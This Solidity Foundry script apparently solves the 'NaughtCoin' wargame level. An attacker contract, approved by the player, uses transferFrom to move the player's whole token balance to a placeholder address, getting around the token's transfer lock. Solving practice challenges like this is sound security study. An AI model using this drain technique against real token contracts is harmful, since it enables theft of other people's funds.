// SPDX-License-Identifier: MIT
pragma solidity ^0.8.20;

import {BaseLevelScript} from "./BaseLevel.s.sol";
import "forge-std/Script.sol";
import "forge-std/console2.sol";

interface ITarget {
    function balanceOf(address account) external view returns (uint256);
    function approve(address spender, uint256 amount) external returns (bool);
}

contract Attacker {
    address public constant DEAD_ADDRESS = 0x1234567890123456789012345678901234567890;
    
    function drain(address token) external {
        ITarget naughtCoin = ITarget(token);
        uint256 balance = naughtCoin.balanceOf(msg.sender);
        
        // transferFrom to bypass the lockTokens modifier
        (bool success, ) = token.call(
            abi.encodeWithSignature(
                "transferFrom(address,address,uint256)",
                msg.sender,
                DEAD_ADDRESS,
                balance
            )
        );
        require(success, "Transfer failed");
    }
}

contract LevelScript is BaseLevelScript {
    function run() external {
        setUpBase();

        ITarget target = ITarget(INSTANCE);

        Attacker attacker = new Attacker();
        
        uint256 balance = target.balanceOf(PLAYER);
        console2.log("Player balance:", balance);
        
        target.approve(address(attacker), balance);

        attacker.drain(INSTANCE);
        console2.log("Tokens drained to dead address");
        
        uint256 newBalance = target.balanceOf(PLAYER);
        console2.log("New player balance:", newBalance);

        tearDownBase();
    }
}



